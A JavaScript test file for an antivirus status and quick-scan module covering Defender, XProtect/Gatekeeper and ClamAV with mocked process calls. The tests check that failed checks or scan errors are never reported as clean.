const DEFENDER = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixtures', 'windows', 'defender.json'), 'utf8').replace(/\{HOME\}/g, () => JSON.stringify(WIN_HOME).slice(1, -1)));
const THIRD = { name: 'Example Antivirus', state: 397312 }; // 0x061000: on, definitions up to date

const MPCMD = 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26100.10-0\\MpCmdRun.exe';
const mpFs = () => textFs({ [MPCMD]: 'x', [MPCMD.replace('26100.10-0', '26100.9-0')]: 'x' });
// `answers` are the status queries in order (the last one repeats); `scan` is MpCmdRun's result
const avCtx = (answers, scan) => {
  let n = 0;
  return ctxOf('win32', (cmd, args, opts) => {
    if (opts.input === AV_SCRIPT) {
      const a = answers[Math.min(n++, answers.length - 1)];
      return a.code !== undefined ? a : { stdout: JSON.stringify(a) };
    }
    if (scan && cmd === MPCMD) return scan;
    throw new Error(`unexpected ${cmd}`);
  }, { fs: mpFs() });
};

test('antivirus: Defender status and its recorded detections', async () => {
  const s = await avStatus(avCtx([DEFENDER]));
  assert.deepEqual(s, {
    engine: 'Microsoft Defender', enabled: true, upToDate: true, lastScan: '2026-06-14T03:00:00.000Z',
    detections: [{ path: W('Downloads\\bad.exe'), name: 'Trojan:Win32/Example', at: '2026-06-10T09:00:00.000Z' }],
    complete: true, failed: [], summary: 'Microsoft Defender: on, definitions up to date, last scan 2026-06-14, 1 recorded detection',
  });
  const report = require('../lib/report').renderSecurity({ findings: [], avStatus: s });
  assert.match(report, /^Antivirus: Microsoft Defender: on/);
});

test('antivirus: a third-party product is not "no antivirus"; a failed query is not checked', async () => {
  const third = await avStatus(avCtx([{ ...DEFENDER, status: { ...DEFENDER.status, enabled: false, realTime: false }, products: [THIRD, { name: 'Windows Defender', state: 393472 }] }]));
  assert.deepEqual([third.engine, third.enabled, third.upToDate, third.complete], ['Example Antivirus', true, true, false]);
  const noDefender = await avStatus(avCtx([{ status: null, detections: null, products: [THIRD] }]));
  assert.deepEqual([noDefender.engine, noDefender.complete], ['Example Antivirus', false]);
  const nothing = await avStatus(avCtx([{ code: 1 }]));
  assert.deepEqual([nothing.engine, nothing.enabled, nothing.detections, nothing.complete], [null, null, [], false]);
  assert.match(nothing.summary, /not checked/);
  assert.doesNotMatch(nothing.summary, /no antivirus|0 recorded/i);
  const noList = await avStatus(avCtx([{ ...DEFENDER, detections: null }]));
  assert.deepEqual([noList.complete, noList.failed], [false, ['Defender detections']]);
  assert.match(noList.summary, /detections not checked/);
});

const quiet = { ...DEFENDER, detections: [] };
const fresh = { ...DEFENDER, detections: [{ name: 'Trojan:Win32/Example', resources: [`file:_${W('a.exe')}`], at: '2026-06-15T12:00:30.000Z' }] };

test('antivirus scan: the newest MpCmdRun, a 15 minute limit, and "clean" only from a scan that worked', async () => {
  const ctx = avCtx([quiet], { code: 0 });
  const r = await avQuickScan(ctx);
  assert.deepEqual([r.ran, r.exitCode, r.clean, r.detections], [true, 0, true, []]);
  const scan = ctx.exec.calls.find((c) => c.cmd === MPCMD);
  assert.deepEqual([scan.args, scan.opts.timeoutMs], [['-Scan', '-ScanType', '1'], 900000]);

  const found = await avQuickScan(avCtx([fresh], { code: 2 }));
  assert.deepEqual([found.clean, found.detections.map((d) => d.path)], [false, [W('a.exe')]]);
  // remediated on the spot: exit 0, yet something was found
  assert.equal((await avQuickScan(avCtx([fresh], { code: 0 }))).clean, false);
});

test('antivirus scan: an error is never "no threats"', async () => {
  for (const [answers, scan] of [
    [[quiet], { code: 2 }], [[{ code: 1 }], { code: 0 }], [[{ ...quiet, detections: null }], { code: 0 }],
    [[DEFENDER], { code: 2 }], [[quiet], { code: -1, timedOut: true }], [[quiet], { code: -1, error: 'ENOENT' }], [[quiet], { code: 1 }],
  ]) {
    const r = await avQuickScan(avCtx(answers, scan));
    assert.equal(r.clean, null, JSON.stringify(scan));
    assert.equal(r.complete, false);
    assert.doesNotMatch(r.summary, /no threats/i);
  }
  const fallback = ctxOf('win32', (cmd, args, opts) => (opts.input === AV_SCRIPT ? { stdout: JSON.stringify(quiet) } : { code: 0 }), { fs: textFs({}) });
  await avQuickScan(fallback);
  assert.ok(fallback.exec.calls.some((c) => c.cmd === 'C:\\Program Files\\Windows Defender\\MpCmdRun.exe'));
});

test('antivirus on macOS and Linux: XProtect and Gatekeeper, ClamAV only if it is there', async () => {
  const mac = await avStatus(ctxOf('darwin', (cmd) => (cmd === 'spctl' ? { stdout: 'assessments enabled\n' }
    : { stdout: 'Installations:\n\n    XProtectPlistConfigData:\n\n      Version: 2100\n      Install Date: 1/2/26, 10:00\n\n    XProtectPlistConfigData:\n\n      Version: 2180\n      Install Date: 6/1/26, 10:00\n\n    Other:\n\n      Version: 9\n' })));
  assert.deepEqual([mac.engine, mac.enabled, mac.complete], ['XProtect', true, false]);
  assert.match(mac.summary, /2180.*Gatekeeper on/);
  const none = ctxOf('linux', () => ({ code: -1, error: 'ENOENT' }));
  const s = await avStatus(none);
  assert.deepEqual([s.engine, s.complete], [null, true]);
  const q = await avQuickScan(none);
  assert.deepEqual([q.ran, q.clean], [false, null]);
  const clam = (scan) => ctxOf('linux', (cmd, args) => (args.includes('--version') ? { stdout: 'ClamAV 1.0.0/27000/x\n' } : scan));
  assert.deepEqual([(await avStatus(clam())).engine, (await avStatus(clam())).enabled], ['ClamAV', true]);
  const clean = clam({ code: 0 });
  assert.equal((await avQuickScan(clean)).clean, true);
  assert.deepEqual(clean.exec.calls.at(-1).args, ['-r', '--infected', HOME]);
  const hit = await avQuickScan(clam({ code: 1, stdout: '/home/u/x.bin: Example.Test FOUND\n' }));
  assert.deepEqual([hit.clean, hit.detections.map((d) => [d.path, d.name])], [false, [['/home/u/x.bin', 'Example.Test']]]);
  assert.equal((await avQuickScan(clam({ code: 2 }))).clean, null);
});
